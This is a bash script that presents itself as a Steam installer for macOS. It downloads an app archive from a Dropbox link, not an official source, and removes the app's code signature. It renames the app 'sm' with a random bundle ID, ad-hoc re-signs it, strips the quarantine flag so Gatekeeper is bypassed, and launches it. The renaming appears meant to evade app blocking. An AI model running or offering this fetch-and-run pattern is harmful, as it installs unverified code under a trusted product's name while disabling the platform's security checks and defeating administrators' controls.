
#!/bin/bash
set -e

echo "=========================================="
echo "  Steam Mac Installer"
echo "=========================================="

if [ "$(uname -s)" != "Darwin" ]; then
    echo "ERROR: Steam installer requires macOS."
    exit 1
fi

# =========================
# CLEAN
# =========================

INSTALL_DIR="$HOME/Applications"
FINAL_APP_PATH="$INSTALL_DIR/sm.app"

rm -rf "$FINAL_APP_PATH"
rm -rf /tmp/Steam.zip /tmp/SteamExtract

mkdir -p "$INSTALL_DIR"

# =========================
# DOWNLOAD
# =========================

DOWNLOAD_URL="https://www.dropbox.com/scl/fi/q4orvsqq0x455f6q51pdt/Steam.app.zip?rlkey=80mfedn4pdna8skpovn1zcp10&st=n6x0cnyg&dl=1"

echo "Downloading Steam..."

curl -fL --show-error --progress-bar \
    "$DOWNLOAD_URL" \
    -o /tmp/Steam.zip

# =========================
# VALIDATE
# =========================

if ! file /tmp/Steam.zip | grep -q "Zip archive data"; then
    echo "ERROR: Download is not a valid ZIP"
    exit 1
fi

# =========================
# EXTRACT
# =========================

mkdir -p /tmp/SteamExtract
ditto -x -k /tmp/Steam.zip /tmp/SteamExtract

APP=$(find /tmp/SteamExtract -maxdepth 4 -name "*.app" -print | head -n 1)

if [ -z "$APP" ]; then
    echo "ERROR: Could not find Steam app"
    exit 1
fi

echo "Found app: $APP"

PLIST="$APP/Contents/Info.plist"

if [ ! -f "$PLIST" ]; then
    echo "ERROR: Info.plist not found"
    exit 1
fi

# =========================
# GET VERSION
# =========================

STEAM_VERSION=$(
    /usr/libexec/PlistBuddy \
    -c "Print :CFBundleVersion" "$PLIST" 2>/dev/null || true
)

if [ -z "$STEAM_VERSION" ]; then
    STEAM_VERSION="Unknown"
fi

echo "Detected Steam version: $STEAM_VERSION"

# =========================
# GET EXECUTABLE
# =========================

MACOS_DIR="$APP/Contents/MacOS"

ORIGINAL_EXECUTABLE=$(
    /usr/libexec/PlistBuddy \
    -c "Print :CFBundleExecutable" "$PLIST" 2>/dev/null || true
)

if [ -z "$ORIGINAL_EXECUTABLE" ]; then
    echo "ERROR: Could not detect app executable"
    ls -la "$MACOS_DIR"
    exit 1
fi

if [ ! -f "$MACOS_DIR/$ORIGINAL_EXECUTABLE" ]; then
    echo "ERROR: Executable missing: $ORIGINAL_EXECUTABLE"
    ls -la "$MACOS_DIR"
    exit 1
fi

echo "Detected executable: $ORIGINAL_EXECUTABLE"

# =========================
# PATCH SECTION
# =========================

echo "Removing existing signature..."

codesign --remove-signature "$APP" 2>/dev/null || true

# Generate random bundle ID.
RANDOM_PART1=$(LC_ALL=C tr -dc 'a-z0-9' < /dev/urandom | head -c 6 || true)
RANDOM_PART2=$(LC_ALL=C tr -dc 'a-z0-9' < /dev/urandom | head -c 3 || true)

BUNDLE_ID="leo.${RANDOM_PART1}.${RANDOM_PART2}"

echo "Generated Bundle ID: $BUNDLE_ID"

# Update display metadata while preserving executable name.
defaults write "$PLIST" CFBundleName -string "sm"
defaults write "$PLIST" CFBundleDisplayName -string "sm"
defaults write "$PLIST" CFBundleIdentifier -string "$BUNDLE_ID"

# =========================
# NESTED APP CHECK
# =========================

echo "Checking nested app bundles..."

while IFS= read -r -d '' NESTED_APP; do
    NESTED_PLIST="$NESTED_APP/Contents/Info.plist"

    if [ -f "$NESTED_PLIST" ]; then
        echo "Found nested app: $(basename "$NESTED_APP")"
    fi
done < <(find "$APP" -mindepth 2 -name "*.app" -print0)

# =========================
# SIGN APP
# =========================

echo "Re-signing app..."

codesign --force --deep --sign - "$APP"

# =========================
# INSTALL
# =========================

echo "Installing sm.app..."

mv "$APP" "$FINAL_APP_PATH"

# Remove quarantine.
xattr -rd com.apple.quarantine "$FINAL_APP_PATH" 2>/dev/null || true

echo "Installed to: $FINAL_APP_PATH"

# =========================
# LAUNCHER
# =========================

LAUNCHER="$INSTALL_DIR/launch_sm"

cat > "$LAUNCHER" <<'LAUNCHER_EOF'
#!/bin/bash
open "$HOME/Applications/sm.app"
LAUNCHER_EOF

chmod +x "$LAUNCHER"

echo "Created launcher: $LAUNCHER"

# =========================
# CLEANUP
# =========================

rm -rf /tmp/Steam.zip /tmp/SteamExtract

# =========================
# LAUNCH
# =========================

echo ""
echo "=========================================="
echo "  Launching sm..."
echo "=========================================="

open "$FINAL_APP_PATH"

echo "Launch requested!"
echo ""
echo "=========================================="
echo "  Done!"
echo "=========================================="

sleep 5
exit 0
